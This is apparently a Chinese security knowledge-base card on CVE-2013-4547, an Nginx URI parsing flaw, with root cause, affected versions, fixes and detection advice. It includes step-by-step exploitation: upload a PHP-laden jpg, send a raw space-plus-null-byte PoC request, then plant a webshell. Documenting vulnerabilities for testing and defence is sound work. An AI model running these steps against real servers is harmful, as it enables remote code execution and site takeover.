---
id: web-generic-file-upload-nginx-unencoded-space-null-parse
title: Nginx 文件名解析漏洞（CVE-2013-4547）：URI 未编码空格 + 空字节让 1.jpg[空格][0x00].php 以 PHP 执行
type: scenario
domain: web
path: web/generic/file-upload
technique: nginx-unencoded-space-null-byte-extension-parse
tags:
- nginx
- file-upload
- parsing
- null-byte
- cve-2013-4547
- fastcgi
- php
cve:
- CVE-2013-4547
severity: high
confidence: high
status: verified
affected_versions: Nginx 0.8.41 ~ 1.4.3 / 1.5.0 ~ 1.5.7（原文明确）
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V960
  verified_at: '2026-11-18T07:28:04+08:00'
  notes: 已对照原文与图7核对：原文明确影响版本 Nginx 0.8.41~1.4.3 / 1.5.0~1.5.7；图7 Burp Hex 显示请求行为 /uploadfiles/1.jpg 原始20 00.php 且回显 PHP Version 5.6.30，与卡片一致。修正：原理段 %20%00 表述与利用步骤'不能URL编码'自相矛盾，统一按原文 Burp Hex 原始 20 00 字节描述；修复版本明确为1.4.4/1.5.8及以后。未执行PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-nginx-unencoded-space-null-parse/
draft: false
kb_aliases:
- CVE-2013-4547
- Nginx 文件名解析漏洞
- Nginx 空格 空字节 解析
- test.jpg 0x20 0x00 .php
- Nginx 0.8.41-1.4.3 漏洞
---

## 一句话结论

受影响版本 Nginx（0.8.41~1.4.3、1.5.0~1.5.7）在解析 URI 时不会对未编码的空格（0x20）与空字节（0x00）做正确校验：当 `location ~ \.php$` 只按后缀匹配 PHP 时，请求 `/1.jpg[0x20][0x00].php` 会以 `.php` 结尾匹配到该 location，但传给 FastCGI 的 `SCRIPT_FILENAME` 保留 `1.jpg[空格]`，php-fpm 打开以空格结尾的 jpg 文件当作 PHP 执行——上传任意含 PHP 代码的 jpg 即可 RCE。

## 原理

- 典型配置：
  ```nginx
  location ~ \.php$ {
      fastcgi_param SCRIPT_FILENAME /var/www/html$fastcgi_script_name;
      fastcgi_pass 127.0.0.1:9000;
  }
  ```
  Nginx 只对 URI 做正则后缀匹配；受影响版本允许 URI 中出现未编码的空格和 `%00`，且把它们原样带进 `$fastcgi_script_name`/`SCRIPT_FILENAME`。
- 请求行构造 `/1.jpg[0x20][0x00].php`（原文在 Burp Hex 视图把文件名尾部改写为原始 `20 00` 字节）时：正则 `\.php$` 命中 → 请求进入 PHP location；`SCRIPT_FILENAME` 为 `.../1.jpg \0.php`，php-fpm 在打开文件时把空字节视为字符串结束，实际执行 `1.jpg `（空格结尾）。
- 前端判断的扩展名（.php）与后端实际执行的文件（.jpg）不一致，这就是解析漏洞本质：不是文件内容问题，而是 Nginx 与 FastCGI/PHP 对同一 URI 的解析边界不同。
- 之所以要"空格结尾的文件"：Nginx 把空格当作路径一部分传给后端，因此需要上传一个文件名能以空格结尾的文件（Windows/Linux 对尾随空格的处理不同，原文用 hex 编辑把文件名末尾字节改为 `20 00`）。

## 触发条件

- Nginx 版本在受影响区间，且以 fastcgi 方式解析 PHP（`location ~ \.php$` 常见配置）；
- 能上传一个内容为 PHP 代码、文件名以空格结尾（或可构造为空格结尾）的图片/文本文件；
- `/usr/local/nginx/sbin/nginx -v`、响应头 `Server` 或指纹可确认版本。

## 利用步骤

1. 确认 Nginx 版本落入受影响区间，站点为 fastcgi PHP 架构；
2. 上传含 `<?php phpinfo();?>` 的 `1.jpg`（或上传后用 hex 编辑文件名/构造尾部 `20 00`，原文：先写成 `1.jpgaa.php` 再在 hex 中改成 `20 00`）；
3. Burp 构造请求行：`GET /uploadfiles/1.jpg[0x20][0x00].php HTTP/1.1`，按原文在 Hex 视图把对应位置字节改为原始 `20 00`（原文即用此方式复现，未使用 URL 编码形式）；
4. 响应返回 phpinfo/PHP 代码执行结果即成功；
5. 替换 jpg 内容为一句话/内存马，继续 getshell。

## PoC

```http
GET /uploadfiles/1.jpg .php HTTP/1.1
Host: target
# 其中 " " 为 0x20 空格字节，其后紧跟 0x00 空字节，再是 ".php"
# Burp Hex 视图中应看到：31 2e 6a 70 67 20 00 2e 70 68 70

HTTP/1.1 200 OK
# 响应体为 PHP Version 5.6.30 的 phpinfo
```

## 变体与关联

- 与 `cgi.fix_pathinfo=1` 的 `/test.jpg/x.php` 解析不同：本漏洞不需要 fix_pathinfo，问题在 Nginx 对空格/空字节的处理；两者常被并称为"Nginx 解析漏洞"（该别名下的已知绕过还包括 `/test.jpg/.php` 等）。
- 与 Apache 多后缀解析、IIS `;` 截断/目录名解析同属"扩展名解析差异"一类；相关卡见 file-upload 目录。
- 修复：升级 Nginx 到修复版本；临时可在配置中拒绝含 `%00`/空格的 URI。

## 检测与防御

- 升级 Nginx 到受影响区间之后的修复版本（1.4.4 / 1.5.8 及以后）；
- 上传目录禁止 PHP 执行（`location ^~ /uploadfiles/ { ... }` 且不进入 php location），文件名白名单校验、禁止尾随空格/空字节；
- WAF：拦截 URI 中的原始空格与空字节；
- 审计：访问日志中出现 `%20%00` 或 hex 20 00 的 URI、上传目录内 php 执行事件。
